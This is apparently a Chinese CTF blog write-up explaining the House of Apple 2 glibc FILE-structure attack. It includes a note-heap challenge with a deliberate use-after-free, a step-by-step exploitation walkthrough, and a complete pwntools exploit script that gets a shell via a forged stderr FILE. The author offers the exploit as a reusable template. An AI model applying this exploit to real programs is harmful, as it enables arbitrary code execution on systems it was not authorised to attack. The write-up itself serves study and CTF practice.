---
title: House of Apple X
published: 2026-11-30
description: "House of Apple"
tags: ["ctfwp", "heap"]
category: ctf
draft: False                  # 这个是 草稿，如果为 True 则最终无法显示
---


## 关于 House of Apple X

House of Apple  是由安全研究员 Roderickchan提出的一系列新型 glibc IO 攻击方法。 在高版本 glibc 2.30+ 逐渐移除 __malloc_hook / __free_hook 等全局hook后，传统的堆劫持手段逐渐失效， IO_FILE 结构的构造成为唯一出路。

House 系列借鉴了早期的 Houses of Prime 和 House of Orange 等命名风格出自作者命名偏好，和水果没有半毛钱关系。


## House of Apple 2 (HOAA2)


House of Apple 2 是指在仅给予一次 largebin attack 任意地址写入堆地址 的条件下， 对于 _IO_FILE 结构体进行精细伪造， 通过触发 _IO_wfile_overflow 这条特殊的调用链劫持程序执行流， 最终执行任意函数（eg system）或者栈迁移大 ROP 链， HOAA2 在 libc 2.24 及以上的高版本均可调用。 且在 glibc 2.35 2.36 2.37 2.41 均有成功利用的案例


vtable： 虚函数表， 按照宏定义调用已经定义了函数

IO_FILE_plus 结构: 每个文件 如stdout 都应对了一个结构，包含了缓冲区的信息， 包含了缓冲区域的信息(_flags, _IO_read_ptr etc.) 操作函数的表指针 vtable， 以及用于处理宽字符的 _wide_data 指针

_IO_flush_all_lockup： 程序 exit() 或从 main 返回的时候会调用他， 他的任务是刷新所有流的缓冲区，并调用每个文件的 _IO_OVERFLOW 函数。


_IO_wfile_overflow: 当文件以宽字符模式(_mode > 0) 且有未写出的数据 (_IO_write_ptr > _IO_write_base )时， _IO_OVERFLOW 宏指向的函数会变为此函数。

_IO_WDOALLOCATE：在 _IO_wdoallocbuf 种被调用，用于分配宽字符缓冲区， 器最终会调用 *_wide_vtable 中偏移 0x68 处的函数指针


glibc 2.24 后引入了 vtable 的校验机制， 会验证 vtable 指针是否指向一个合法的区间，防止直接调用伪造的 vtable

对于 glibc 2.42 之后的版本可以尝试 从 Tcache attack 改 _IO_2_1_stderr 让后正常调用 apple2 的调用链

所以 HOAA2 绕开了 直接篡改 vtable，转而劫持了 _wide_vtable 由于这个结构体不在校验范围内所以可以在堆上直接伪造， 骗过安全检查

```text

攻击链:
exit(0) -> _IO_cleanup() -> _IO_flush_all_lockp() -> _IO_OVERFLOW(modified) -> _IO_wfile_OVERFLOW -> _IO_wdoallocatebuf() -> _IO_doallocate(modified) -> backdoor

调用条件
exit()/ main return -
    -> fcloseall()
        -> _IO_cleanup()
            -> _IO_flush_all_lockup()
                -> 遍历 _IO_list_all (IO_FILE 链表)
                -> 满足条件 -> 调用结构体中的 vtable 的 _overflow 函数
                    -> 条件1 ： fp -> _mode <= 0 && fp -> _IO_write_base 不能满足
                    -> 条件2 ： (_IO_vtable_offset(fp) == 0 && fp -> _mode > 0 &&
                     fp-> _wide_data -> _IO_write_ptr > fp->_wide_data_base) 需要满足

_IO_wfile_overflow
    -> _IO_wdoallocbuf
        -> _IO_WDOALLOCATE
            -> 调用 *(fp->_wide_data->_wide_vtable + 0x68) 作为 __doallocate
                -> 劫持 __doallocate 为任意函数 如( system 或者 ROP 链)
```

### 总结
1. fp -> _mode > 0
2. fp -> _IO_write_ptr > fp -> _IO_write_base
3. fp -> _wide_data -> _IO_buf_base == 0
4. fp -> _flag & _IO_CURRENTLY_PUTTING(0x800) != 0
5. fp -> _flag & _IO_UNBUFFERED(0x2) == 0
6. fp -> _vtable _IO_wdile_jumps
7. fp -> vtable = _IO_wfile_jumps

推荐的 _flags 取值为 0xfbad1800


## 例题

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>

#define MAX_NOTE 16
#define MAX_SIZE 0x500

typedef struct {
    size_t size;
    char *ptr;
} Note;

static Note notes[MAX_NOTE];

static void read_n(void *buf, size_t n)
{
    size_t got = 0;
    while (got < n) {
        ssize_t r = read(STDIN_FILENO, (char *)buf + got, n - got);
        if (r <= 0)
            exit(1);
        got += (size_t)r;
    }
}

static size_t read_num(const char *prompt)
{
    char buf[64];
    printf("%s", prompt);
    if (fgets(buf, sizeof(buf), stdin) == NULL)
        exit(1);
    return strtoul(buf, NULL, 0);
}

static void menu(void)
{
    puts("==============================");
    puts("        myq heap challenge     ");
    puts("==============================");
    puts("1. add");
    puts("2. edit");
    puts("3. show");
    puts("4. delete");
    puts("5. exit");
    puts("==============================");
    printf("choice> ");
}

int main(void)
{
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    puts("A simple note heap. Good luck!");
    for (;;) {
        menu();
        size_t choice = read_num("");

        if (choice == 1) {
            size_t idx = read_num("index> ");
            if (idx >= MAX_NOTE) {
                puts("invalid index");
                continue;
            }
            if (notes[idx].ptr != NULL) {
                puts("slot is not empty");
                continue;
            }
            size_t size = read_num("size> ");
            if (size == 0 || size > MAX_SIZE) {
                puts("invalid size");
                continue;
            }
            char *p = malloc(size);
            if (p == NULL) {
                puts("malloc failed");
                exit(1);
            }
            printf("data> ");
            read_n(p, size);
            notes[idx].size = size;
            notes[idx].ptr = p;
            puts("added");
        } else if (choice == 2) {
            size_t idx = read_num("index> ");
            if (idx >= MAX_NOTE || notes[idx].ptr == NULL) {
                puts("invalid index");
                continue;
            }
            printf("data> ");
            read_n(notes[idx].ptr, notes[idx].size);
            puts("edited");
        } else if (choice == 3) {
            size_t idx = read_num("index> ");
            if (idx >= MAX_NOTE || notes[idx].ptr == NULL) {
                puts("invalid index");
                continue;
            }
            size_t n = notes[idx].size;
            if (n > 0x40)
                n = 0x40;
            printf("data: ");
            write(STDOUT_FILENO, notes[idx].ptr, n);
            putchar('\n');
        } else if (choice == 4) {
            size_t idx = read_num("index> ");
            if (idx >= MAX_NOTE || notes[idx].ptr == NULL) {
                puts("invalid index");
                continue;
            }
            free(notes[idx].ptr);
            /* BUG: the pointer is deliberately not cleared. */
            puts("deleted");
        } else if (choice == 5) {
            puts("bye");
            exit(0);
        } else {
            puts("invalid choice");
        }
    }
}

// CFLAG = -O0 -g -fno-stack-protector -no-pie -Wl,-z,relro,-z,now
```

`myq` 是一个菜单式 note heap：

```text
1. add
2. edit
3. show
4. delete
5. exit
```

- 最多 16 个 note。
- 单次分配大小 `1 ~ 0x500`。
- `delete` 之后**没有把指针置空**，因此存在 UAF，`edit/show/delete` 都可以继续操作已经释放的 chunk。
- 题目使用 Ubuntu 24.04 的 glibc 2.39。
- 二进制为 No PIE、Full RELRO、NX、无 Canary。

题目本身没有 `win` 函数，也没有后门，目标是通过 House of Apple 2 在 `exit` 时执行 `system("  sh")`。

---

## 2. 漏洞分析

核心漏洞在删除逻辑：

```c
free(notes[idx].ptr);
/* BUG: the pointer is deliberately not cleared. */
```

`notes[idx].ptr` 仍然保存原来的堆地址，所以：

- `show(idx)` 可以读取 freed chunk 的内容，用于泄露 libc / heap。
- `edit(idx)` 可以改写 freed chunk 的 `fd`，用于 tcache poisoning。
- `delete(idx)` 不置空，理论上还可以再次 free；不过本题不需要 double free，重复 free 会触发 tcache 检测。

利用分为三步：

1. 用 unsorted bin 泄露 libc 和 heap。
2. 用 tcache poisoning 在 `_IO_2_1_stderr_` 上分配 chunk。
3. 在 stderr 上伪造 FILE，走 House of Apple 2，在 `exit` 时调用 `system`。

---

## 3. 堆布局

为了同时拿到 libc 和 heap 地址，先布置 5 个 chunk：

| note | 大小 | 作用 |
| --- | --- | --- |
| 0 | `0x4f0` | 大 chunk A，用来进 unsorted bin |
| 1 | `0x20` | guard G，阻止 A 和 B 合并 |
| 2 | `0x20` | guard H，阻止 A 和 B 合并 |
| 3 | `0x4f0` | 大 chunk B，用来进 unsorted bin |
| 4 | `0x20` | guard T，阻止 B 和 top chunk 合并 |

为什么需要这么多 guard：

- 如果 A、B 相邻，free A 再 free B 时会发生向后合并，变成一个 `0xa00` 的大 chunk，拿不到两个独立的 unsorted 指针。
- 如果 B 紧邻 top chunk，free B 时 B 会被并入 top，`B->fd` 会变成 NULL，同样无法泄露。
- 因此 G/H 把 A、B 隔开，T 把 B 和 top 隔开。

操作：

```python
delete(0)   # free A
delete(3)   # free B
leak = show(0)
```

此时 A 在 unsorted bin 中，A 的 `fd` 和 `bk` 分别是：

```text
A->fd = main_arena + 0x60   # unsorted bin 的地址
A->bk = B chunk             # 后插入的 B
```

`show(0)` 最多输出 `0x40` 字节，前两个 qword 就够：

```python
libc_leak = u64(leak[0:8])   # main_arena + 0x60
B_chunk   = u64(leak[8:16])  # B 的 chunk 地址
libc_base = libc_leak - 0x204b20
```

本题 libc 中：

```text
main_arena        = 0x204ac0
main_arena + 0x60 = 0x204b20
```

---

## 4. 从 B 切出后续 chunk

拿到 `B_chunk` 后，依次申请：

```python
add(5, 0xe0, ...)   # C1
add(6, 0xe0, ...)   # C2
add(7, 0x100, ...)  # W：fake _IO_wide_data
```

B 是一个 `0x500` 的 unsorted chunk，请求 `0xe0` 时实际 chunk size 是 `0xf0`，从 B 切分后地址关系为：

```text
C1 chunk = B
C1 user  = B + 0x10

C2 chunk = B + 0xf0
C2 user  = B + 0x100

W  chunk = B + 0x1e0
W  user  = B + 0x1f0
```

所以：

```python
C1 = B_chunk + 0x10
C2 = B_chunk + 0x100
W  = B_chunk + 0x1f0
```

W 用来放伪造的 `struct _IO_wide_data`。

---

## 5. Tcache poisoning 到 stderr

`C1`、`C2` 都是 `0xe0` 的请求，对应 tcache 的 `0xf0` bin。先 free C1，再 free C2：

```python
delete(5)
delete(6)
```

此时 tcache 中：

```text
tcache[0xf0] -> C2 -> C1
count = 2
```

`C2->fd` 被 glibc 用 safe-linking 编码：

```text
C2->fd = C1 ^ (C2 >> 12)
```

我们通过 UAF 改写 C2 的 `fd`，目标是 `_IO_2_1_stderr_`：

```python
stderr = libc_base + libc.sym['_IO_2_1_stderr_']
poison = p64(stderr ^ (C2 >> 12)) + b'\x00' * (0xe0 - 8)
edit(6, poison)
```

然后连续分配两次 `0xe0`：

```python
add(8, 0xe0, ...)   # 返回 C2
add(9, 0xe0, ...)   # 返回 stderr
```

第二次分配返回的就是 `_IO_2_1_stderr_`，note 9 的内容会直接覆盖 stderr 的 `struct _IO_FILE`。

> 注意：tcache count 必须是 2，所以必须 free 两个同 size 的 chunk。只 free 一个的话，第一次 malloc 之后 count 变成 0，第二次不会从 tcache 取 stderr。

---

## 6. House of Apple 2

### 6.1 调用链

在 glibc 2.39 中，程序调用 `exit` 后大致走：

```text
exit
 -> __run_exit_handlers
 -> _IO_cleanup
 -> _IO_flush_all
 -> 遍历 _IO_list_all
 -> 检查 fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base
 -> _IO_OVERFLOW(fp, EOF)
 -> vtable->__overflow(fp, EOF)
```

`_IO_2_1_stderr_` 本来就在 `_IO_list_all` 链表中，所以直接覆盖 stderr 即可，不需要再改 `_IO_list_all`。

把 stderr 的 vtable 改成 `_IO_wfile_jumps` 后，`__overflow` 槽位（vtable + 0x18）就是 `_IO_wfile_overflow`。接着：

```text
_IO_wfile_overflow(fp, EOF)
 -> 如果 fp->_wide_data->_IO_write_base == 0
 -> _IO_wdoallocbuf(fp)
 -> fp->_wide_data->_wide_vtable->__doallocate(fp)
 -> system(fp)
```

最后一句就是 House of Apple 2 的核心：把 wide vtable 的 `__doallocate` 改成 `system`，并把 FILE 指针作为参数传给 `system`。

### 6.2 伪造 `_IO_wide_data`

`struct _IO_wide_data` 的关键偏移：

```text
0x18  _IO_write_base
0x30  _IO_buf_base
0xe0  _wide_vtable
```

在 W 上布置：

```python
wide = bytearray(0x100)
wide[0xe0:0xe8] = p64(W + 0x80)  # fake _IO_jump_t
wide[0xe8:0xf0] = p64(system)    # __doallocate
```

为什么 fake vtable 放在 `W + 0x80`：

- `_wide_vtable` 在 wide_data 的 `0xe0`。
- `__doallocate` 在 `_IO_jump_t` 的 `0x68`。
- 所以 `W + 0x80 + 0x68 = W + 0xe8`，正好放 `system`。

同时 wide_data 的 `_IO_write_base`（`W+0x18`）和 `_IO_buf_base`（`W+0x30`）保持 0，满足进入分配分支的条件。

### 6.3 伪造 FILE

fake FILE 的布局：

| 偏移 | 值 | 作用 |
| --- | --- | --- |
| `0x00` | `"  sh\0..."` | `_flags`，同时作为 `system` 的参数 |
| `0x20` | `0` | `_IO_write_base` |
| `0x28` | `1` | `_IO_write_ptr > _IO_write_base` |
| `0x68` | `0` | `_chain = NULL`，终止遍历 |
| `0x70` | `2` | `_fileno` |
| `0x88` | `W + 0x40` | `_lock`，必须可写 |
| `0xa0` | `W` | `_wide_data` |
| `0xc0` | `0` | `_mode <= 0` |
| `0xd8` | `_IO_wfile_jumps` | vtable |

这里有一个容易踩的坑：

- `_flags` 不能直接用 `"/bin/sh"`。`/` 的 ASCII 是 `0x2f`，会置上 `_IO_NO_WRITES`（`0x8`），`_IO_wfile_overflow` 会直接返回。
- 使用 `"  sh"`：首字节 `0x20`，不包含 `_IO_NO_WRITES`，同时 `system("  sh")` 会被 shell 解析成 `sh`。

另一个 2.39 特有的坑：

- `_IO_flush_all` 会读取并锁 `fp->_lock`。如果把 `_lock` 设成 `0`，会在 `mov rax, [rdi+8]` 处崩溃。
- 因此把 `_lock` 指向 `W + 0x40` 这块可写的零区域。

---

## 7. EXP 流程总结

```python
# 1. 堆布局
add(0, 0x4f0, ...)  # A
add(1, 0x20, ...)   # guard
add(2, 0x20, ...)   # guard
add(3, 0x4f0, ...)  # B
add(4, 0x20, ...)   # top guard

# 2. 泄露 libc + heap
delete(0); delete(3)
leak = show(0)
libc_base = u64(leak[:8]) - 0x204b20
B_chunk = u64(leak[8:16])

# 3. 切出 C1/C2/W
C1 = B_chunk + 0x10
C2 = B_chunk + 0x100
W  = B_chunk + 0x1f0
add(5, 0xe0, ...)
add(6, 0xe0, ...)
add(7, 0x100, wide_data)

# 4. tcache poison -> stderr
delete(5); delete(6)
edit(6, p64(stderr ^ (C2 >> 12)) + ...)
add(8, 0xe0, ...)  # C2
add(9, 0xe0, fake_FILE)  # stderr

# 5. 退出触发
choice(5)
```

EXP 完整代码见 [exp.py](./exp.py)。

---

## 8. 运行结果

本地执行：

```bash
python3 exp.py TEST=1
```

输出类似：

```text
[+] libc leak : 0x7277ae204b20
[+] libc base : 0x7277ae000000
[+] B chunk   : 0x1297d7f0
PWNED
uid=1000(yoyo) gid=1000(yoyo) ...
flag{house_of_apple_2_is_tasty}
```

看到 `PWNED` 和 `uid=` 就说明 `system` 已经被调用，shell 命令执行成功。

拿到 shell 后，退出 shell 时进程可能会再触发一次 SIGSEGV，这是因为 `_IO_wfile_overflow` 在 `system` 返回后还会继续访问伪造的 FILE 结构。shell 已经拿到，不影响利用。

---

## 9. 关键偏移速查

本题随附 libc：Ubuntu 24.04 glibc 2.39，Build ID `8cebda42d140fc2b09639f8b13a5d5f2e617ef09`。

```text
system                 0x58750
_IO_wfile_jumps        0x203228
_IO_2_1_stderr_        0x2054e0
main_arena             0x204ac0
main_arena + 0x60      0x204b20   # unsorted fd 泄露点
```

如果更换 libc，至少需要重新确认：

- `system`
- `_IO_wfile_jumps`
- `_IO_2_1_stderr_`
- unsorted bin `fd` 相对于 libc base 的偏移

前三项可以直接用 pwntools 的 `libc.sym[...]` 获取；最后一项需要在该 libc 中确认 `main_arena` 的位置。


以下是 exp， 当然其中的构造方式可以当成板子
```python
from pwn import *

file = "./myq"
host = "127.0.0.1"
port = 1234

is_remote = False

context.log_level = "debug"
context.binary = file


if is_remote:
    p = remote(host, port)
else:
    p = process(file)

elf = ELF(file)
rop = ROP(elf)
libc = ELF("./libc.so.6", checksec = False)

# 基本调用函数

def sl(x):
    p.sendline(x if isinstance(x, bytes) else str(x).encode())

def add(idx, size, data):
    sl(1)
    p.sendafter(b'index> ', str(idx).encode() + b'\n')
    p.sendafter(b'size> ', str(size).encode() + b'\n')
    p.sendafter(b'data> ', data.ljust(size, b'\x00'))
    out = p.recvuntil(b'added')
    if args.DEBUG:
        log.info(out)

def edit(idx, data):
    sl(2)
    p.sendafter(b'index> ', str(idx).encode() + b'\n')
    p.sendafter(b'data> ', data)
    p.recvuntil(b'edited')

def show(idx, n=0x40):
    sl(3)
    p.sendafter(b'index> ', str(idx).encode() + b'\n')
    p.recvuntil(b'data: ')
    out = p.recvn(n)
    p.recvline()
    return out

def delete(idx):
    sl(4)
    p.sendafter(b'index> ', str(idx).encode() + b'\n')
    p.recvuntil(b'deleted')

# unsordbin leak

add(0, 0x4f0, b"A")
add(1, 0x20, b"gap")
add(2, 0x20, b"gap")
add(3, 0x4f0, b"B")          # size ≤ 0x408 会进入 tcache 
                             # size = 0x500
add(4, 0x20, b"gap")

delete(0)
delete(3)

leak = show(0)

libc_addr = u64(leak[0: 8]) - 0x204b20
B_addr = u64(leak[8: 16])


log.info(f"libc_addr: {hex(libc_addr)}")
log.info(f"chunkB: {hex(B_addr)}")

C1 = B_addr + 0x10
C2 = B_addr + 0x100
W  = B_addr + 0x1f0 # fake struct _IO_2_1_stderr_

log.info(f"C1={C1:#x} C2={C2:#x} W={W:#X}")

# tcache[0xf0] -> C2 -> C1
# count = 2

# C2 -> fd = C1 ^ (C2 >> 12)

stderr = libc_addr + libc.sym["_IO_2_1_stderr_"]
system_addr = libc_addr + libc.sym["system"]
wfile_jumps = libc_addr + libc.sym["_IO_wfile_jumps"]

poison = p64(stderr ^ (C2 >> 12)) + b"\x00" * (0xe0 - 8)

wide = bytearray(0x100)
wide[0xe0:0xe8] = p64(W + 0x80)
wide[0xe8:0xf0] = p64(system_addr)

# input(f"pwndbg -p {p.pid}")
# 此时从 chunk B 中拿去空间
add(5, 0xe0, b"C1")  # C1  size = 0xf0  B
add(6, 0xe0, b"C2")  # C2  size = 0xf0  B + 0x100
add(7, 0x100, bytes(wide))# B + 0x1f0  

delete(5)
delete(6)

edit(6, poison)

add(8, 0xe0, b"pad".ljust(0xe0, b"\x00"))
# Fake FILE at _IO_2_1_stderr_.  The first qword is also the system() command.
fake = bytearray(0xe0)
fake[0x00:0x08] = b'  sh\x00\x00\x00\x00'  # _flags; low byte avoids _IO_NO_WRITES
fake[0x20:0x28] = p64(0)                   # _IO_write_base
fake[0x28:0x30] = p64(1)                   # _IO_write_ptr > _IO_write_base
fake[0x68:0x70] = p64(0)                   # _chain = NULL
fake[0x70:0x74] = p32(2)                   # _fileno
fake[0x88:0x90] = p64(W + 0x40)            # _lock (must be writable in glibc 2.39)
fake[0xa0:0xa8] = p64(W)                   # _wide_data
fake[0xc0:0xc4] = p32(0)                   # _mode <= 0
fake[0xd8:0xe0] = p64(wfile_jumps)         # vtable
add(9, 0xe0, bytes(fake))

sl(5)

p.interactive()
```
